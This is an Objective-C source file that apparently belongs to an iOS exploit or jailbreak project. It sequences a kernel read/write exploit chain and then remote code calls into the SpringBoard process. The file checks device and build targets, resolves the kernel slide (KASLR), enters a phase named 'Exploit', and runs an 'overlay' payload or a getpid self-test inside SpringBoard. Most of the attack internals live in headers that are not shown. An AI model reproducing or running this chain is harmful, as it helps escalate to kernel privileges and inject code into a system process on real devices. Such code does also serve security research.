//
//  SpringBoardEngine.m
//  worse_query / Gester
//
//  Runs Terminus and the RemoteCall bridge against SpringBoard. The heavy
//  lifting lives in Terminus/remotecall; this file only sequences init,
//  target selection, the RemoteCall payload and teardown.
//

#import "SpringBoardEngine.h"

#import "demo_target.h"
#import "bulk_session_lease.h"
#import "rc_compat.h"
#import "remotecall.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "remotecall/preflight.h"

#import <sys/sysctl.h>
#import <unistd.h>

extern int frankiesl0p_rc_sbtest(void);

static NSString *SpringBoardSystemValue(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) {
        return @"?";
    }
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"?";
    }
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

NSString *SpringBoardTargetDescription(void)
{
    return [NSString stringWithFormat:@"%@ / %@",
        SpringBoardSystemValue("hw.machine"),
        SpringBoardSystemValue("kern.osversion")];
}

BOOL SpringBoardTargetSupported(void)
{
    NSString *machine = nil;
    NSString *build = nil;
    RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
    if (target == RCDemoTargetUnsupported) return NO;
    if (target == RCDemoTargetDuo24A94425 ||
        target == RCDemoTargetX1Phone24A446) {
        return krw_duo_remotecall_milestone_is_supported();
    }
    return YES;
}

static void SBLog(krw_log_block_t logger, NSString *line)
{
    NSLog(@"[SpringBoard] %@", line);
    if (logger) logger(line);
}

static void SBReport(void (^phase)(SpringBoardPhase),
                     SpringBoardPhase value)
{
    if (phase) phase(value);
}

static void SBReportRemoteStage(void (^phase)(SpringBoardPhase),
                                NSInteger stage)
{
    switch (stage) {
        case 0: SBReport(phase, SpringBoardPhaseFind); break;
        case 1: SBReport(phase, SpringBoardPhaseRemoteCall); break;
        case 2: SBReport(phase, SpringBoardPhaseRemoteCall2); break;
        case 3: SBReport(phase, SpringBoardPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL SBRunDuo(BOOL overlay,
                     void (^phase)(SpringBoardPhase),
                     krw_log_block_t logger)
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached) {
        if (overlay) {
            passed = krw_duo_remote_call(^(NSInteger stage) {
                SBReportRemoteStage(phase, stage);
            }, ^(NSString *line) {
                SBLog(logger, line);
            }, &error);
        } else {
            pid_t remotePID = -1;
            passed = krw_duo_remotecall_getpid(&remotePID, ^(NSString *line) {
                SBLog(logger, line);
            }, &error);
            if (passed) {
                SBLog(logger, [NSString stringWithFormat:
                    @"RemoteCall getpid returned %d", remotePID]);
            }
        }
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        SBLog(logger, [NSString stringWithFormat:
            @"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL SBRunLegacy(BOOL overlay,
                        KRWInfo info,
                        void (^phase)(SpringBoardPhase),
                        krw_log_block_t logger)
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        SBLog(logger, [NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    BOOL passed = NO;
    if (overlay) {
        int status = rc_run(^(NSInteger stage) {
            SBReportRemoteStage(phase, stage);
        });
        passed = (status == 0);
        if (!passed) {
            SBLog(logger, [NSString stringWithFormat:
                @"RemoteCall overlay failed: %d", status]);
        }
    } else {
        SBReport(phase, SpringBoardPhaseFind);
        int status = frankiesl0p_rc_sbtest();
        passed = (status == 0);
        if (!passed) {
            SBLog(logger, [NSString stringWithFormat:
                @"RemoteCall self-test failed: %d", status]);
        } else {
            SBReport(phase, SpringBoardPhaseRemoteCall);
            SBLog(logger, @"RemoteCall getpid matched SpringBoard PID");
        }
    }

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        SBLog(logger, [NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    return passed;
}

static int SBExecute(BOOL overlay,
                     void (^phase)(SpringBoardPhase),
                     krw_log_block_t logger)
{
    NSString *machine = nil;
    NSString *build = nil;
    RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
    if (target == RCDemoTargetUnsupported) {
        SBLog(logger, [NSString stringWithFormat:
            @"unsupported target %@/%@", machine, build]);
        SBReport(phase, SpringBoardPhaseFailed);
        return -1;
    }
    if (target == RCDemoTargetDuo24A94425 ||
        target == RCDemoTargetX1Phone24A446) {
        if (!krw_duo_remotecall_milestone_is_supported()) {
            SBLog(logger, @"exact Duo RemoteCall target profile missing");
            SBReport(phase, SpringBoardPhaseFailed);
            return -1;
        }
    }

    if (target == RCDemoTargetLegacy24B156) {
        NSString *admitError = nil;
        if (!RCBulkSessionAdmit(&admitError)) {
            SBLog(logger, admitError ?: @"bulk session admit failed");
            SBReport(phase, SpringBoardPhaseFailed);
            return -1;
        }
    }

    SBReport(phase, SpringBoardPhaseKaslr);
    krw_log_block_t initLogger = ^(NSString *line) {
        SBLog(logger, line);
        if ([line containsString:@"KASLR RESOLVED"] ||
            [line containsString:@"KASLR CACHE HIT"]) {
            SBReport(phase, SpringBoardPhaseExploit);
        }
    };
    int status = krw_init(initLogger);
    if (status == KRWStatusSlideStaged) {
        status = krw_init(initLogger);
    }
    if (status != KRWStatusOK) {
        SBLog(logger, [NSString stringWithFormat:@"krw_init failed: %@",
            krw_last_error()]);
        SBReport(phase, SpringBoardPhaseFailed);
        return -1;
    }

    KRWInfo info = krw_info();
    SBLog(logger, [NSString stringWithFormat:
        @"krw ready slide=%#llx base=%#llx",
        info.kernelSlide, info.kernelBase]);

    BOOL duoRoute = target == RCDemoTargetDuo24A94425 ||
        target == RCDemoTargetX1Phone24A446;
    BOOL stopAfterInit = [NSProcessInfo.processInfo.arguments
        containsObject:@"-sbStopAfterInit"];
    if (stopAfterInit) {
        SBLog(logger, @"stopping after KRW init as requested");
    }
    BOOL passed = stopAfterInit ? YES :
        (duoRoute ? SBRunDuo(overlay, phase, logger) :
                    SBRunLegacy(overlay, info, phase, logger));

    int deinitStatus = krw_deinit();
    if (deinitStatus != KRWStatusOK) {
        SBLog(logger, [NSString stringWithFormat:
            @"krw_deinit warning: %@", krw_last_error()]);
    }

    SBReport(phase, passed ? SpringBoardPhaseDone : SpringBoardPhaseFailed);
    return passed ? 0 : -1;
}

int SpringBoardRunOverlay(void (^phase)(SpringBoardPhase),
                          krw_log_block_t logger)
{
    return SBExecute(YES, phase, logger);
}

int SpringBoardRunSelfTest(void (^phase)(SpringBoardPhase),
                           krw_log_block_t logger)
{
    return SBExecute(NO, phase, logger);
}
